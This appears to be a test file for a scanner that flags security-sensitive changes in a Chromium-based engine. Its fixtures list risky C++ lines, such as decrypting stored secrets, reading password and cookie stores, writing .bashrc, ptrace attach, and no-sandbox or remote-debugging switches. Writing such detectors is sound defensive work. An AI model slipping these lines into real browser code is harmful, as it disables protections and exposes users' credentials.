  const TREE = "platform/core/engine/src/";

  it("holds the files that decide who may use the desktop's power", () => {
    const held = [
      `${TREE}components/domicile/browser/shell_origin.cc`,
      `${TREE}components/domicile/browser/site_permissions.h`,
      `${TREE}components/domicile/browser/browser_page_throttle.cc`,
      `${TREE}components/domicile/common/electron_schemes.cc`,
      `${TREE}chrome/browser/domicile/domicile_electron_page.cc`,
      `${TREE}content/browser/domicile/domicile_frame_sink_broker.cc`,
    ];
    expect(
      sensitivePathFindings(
        [
          ...held,
          `${TREE}components/domicile/browser/shell_origin_unittest.cc`,
          `${TREE}components/domicile/browser/desk_geometry.cc`,
        ].map((path) => ({ path })),
      ).map(({ path }) => path),
    ).toEqual(held);
    expect(sensitiveKindOf(held[0] ?? "")).toBe("engine-checks");
  });

  it("holds a line that runs a script in a page or opens an address", () => {
    const path = `${TREE}components/domicile/browser/desk_geometry.cc`;
    for (const line of [
      "  frame->ExecuteJavaScript(script, {});",
      "  GetController().LoadURLWithParams(params);",
      "  base::BindOnce(&WebContents::OpenURL, contents);",
      "  content::NavigationController::LoadURLParams params(url);",
      "  guest->Navigate(url);",
      "  host->DispatchProtocolMessage(client, message);",
      "  v8::Script::Compile(context, source);",
      "  window->location()->assign(isolate, url, state);",
    ]) {
      expect(engineLineFindings([{ line, path }])).toMatchObject([
        { path, rule: "sensitive-path" },
      ]);
    }
    expect(engineLineFindings([{ line: "  Load(url);", path }])).toEqual([]);
  });

  it("holds a line that reaches out, asks another program, or writes a file", () => {
    const path = `${TREE}components/domicile/browser/desk_geometry.cc`;
    for (const line of [
      "  contents->DownloadImage(url, false, {}, 0, false, {});",
      "  auto p = std::make_unique<download::DownloadUrlParameters>(url, t);",
      "  g_browser_process->shared_url_loader_factory()->Clone(r);",
      '  BIO* bio = BIO_new_connect("a:1");',
      "  uv_getaddrinfo(loop, request, done, name, nullptr, nullptr);",
      "  webrtc::CreatePeerConnectionFactory(a, b);",
      "  dbus::MethodCall call(interface, method);",
      "  mprotect(page, size, PROT_READ | PROT_EXEC);",
      "  installer = extensions::CrxInstaller::Create(service, {});",
      '  base::WriteFile(home.Append(".bashrc"), text);',
      "  int fd = open(path, O_CREAT | O_WRONLY, 0600);",
      "  std::move(callback).Run(blink::mojom::PermissionStatus::GRANTED);",
      "  partition->GetCookieManagerForBrowserProcess();",
      "  OSCrypt::DecryptString(sealed, &plain);",
      '  line->AppendSwitch(std::string("no-") + rest);',
      "  line->AppendSwitch(name);",
      '  line->AppendArg("--no-" + rest);',
      "  ProfilePasswordStoreFactory::GetForProfile(profile, access);",
      '  base::ScopedFILE file(base::OpenFile(path, "w"));',
      "  base::Move(from, to);",
      "  base::WriteFileNonBlocking(fd, bytes);",
      "  registry->AddExtension(",
      "  if (link(from.c_str(), to.c_str()) != 0) {",
      "  std::filesystem::rename(from, to);",
      "  partition->GetURLLoaderFactoryForBrowserProcess();",
      "  resolver->ResolveHost(host);",
      "  ptrace(PTRACE_ATTACH, pid);",
    ]) {
      expect([line, engineLineFindings([{ line, path }]).length]).toEqual([
        line,
        1,
      ]);
    }
    for (const line of [
      "  base::ReadFileToString(path, &text);",
      "  int fd = open(path, O_RDONLY);",
      "  line->AppendSwitch(kDomicileShellDevServerSwitch);",
      "  line->AppendSwitchASCII(switches::kLang,",
      "class SimpleURLLoader;",
      '#include "services/shared_url_loader_factory.h"',
      '  path = path.AddExtension(".png");',
      "    case CONTENT_SETTING_ALLOW:",
      "  drag->Move(at, modifiers);",
      "  // See the link (below), or bind by name.",
      "  std::move(callback).Run(PermissionStatus::DENIED);",
      "  mmap(nullptr, size, PROT_READ, MAP_SHARED, fd, 0);",
    ]) {
      expect(engineLineFindings([{ line, path }])).toEqual([]);
    }
  });

  it("reads a wrapped switch's name on the next line", () => {
    const path = `${TREE}components/domicile/browser/desk_geometry.cc`;
    const wrapped = (name: string) =>
      engineLineFindings(
        ["  line->AppendSwitchASCII(", `      ${name}, value);`].map(
          (line) => ({ line, path }),
        ),
      );
    expect(wrapped("switches::kLang")).toEqual([]);
    expect(wrapped("name")).toHaveLength(1);
  });

  it("holds a file's whole change once, whatever it names", () => {
    const path = `${TREE}components/domicile/browser/desk_geometry.cc`;
    const held = engineLineFindings([
      {
        line: "  c.AppendSwitch(kNoSandbox); c.AppendSwitch(kNoZygote);",
        path,
      },
      { line: "  frame->ExecuteJavaScript(script, {});", path },
    ]);
    expect(held).toHaveLength(1);
    expect(held[0]?.subject).toBeUndefined();
    expect(held[0]?.why).toMatch(/kNoSandbox, kNoZygote.*ExecuteJavaScript/u);
  });

  it("holds a line that adds a switch which opens the engine up", () => {
    const held = (path: string, line: string) =>
      engineLineFindings([{ line, path }]).length;
    const cc = `${TREE}chrome/browser/domicile/domicile_desk.cc`;
    for (const line of [
      '  command_line.AppendSwitchASCII("remote-debugging-port", "9222");',
      '  c.AppendSwitch("remote-" "debugging-pipe");',
      "  c.AppendSwitch(switches::kLoadExtension);",
      "  c.AppendSwitch(sandbox::policy::switches::kNoSandbox);",
      '  AppendSwitch("--disable-web-security");',
      '  c.AppendSwitchASCII("host-resolver-rules", rules);',
      "  *type = sandbox::mojom::Sandbox::kNoSandbox;",
      '  Relaunch("--type=x --no-sandbox --y");',
      "  start('--no-sandbox');",
      "  * type = Sandbox::kNoSandbox;",
      "  */ c->AppendSwitch(switches::kNoSandbox);",
      "  // */ c->AppendSwitch(switches::kNoSandbox);",
      '  c.AppendSwitchASCII(switches::kDisableFeatures, "IsolateOrigins");',
    ]) {
      expect(held(cc, line)).toBe(1);
      expect(
        held("platform/core/engine/patches/0001-x.patch", `+${line}`),
      ).toBe(1);
    }
    expect(held(cc, '  c.AppendSwitch("domicile-shell");')).toBe(0);
    expect(held(cc.replace(".cc", "_unittest.cc"), "kNoSandbox")).toBe(0);
    expect(
      held("platform/core/engine/patches/0001-x.patch", " kNoSandbox"),
    ).toBe(0);
    expect(held("platform/core/launch/src/x.rs", '"no-sandbox"')).toBe(0);
  });
});
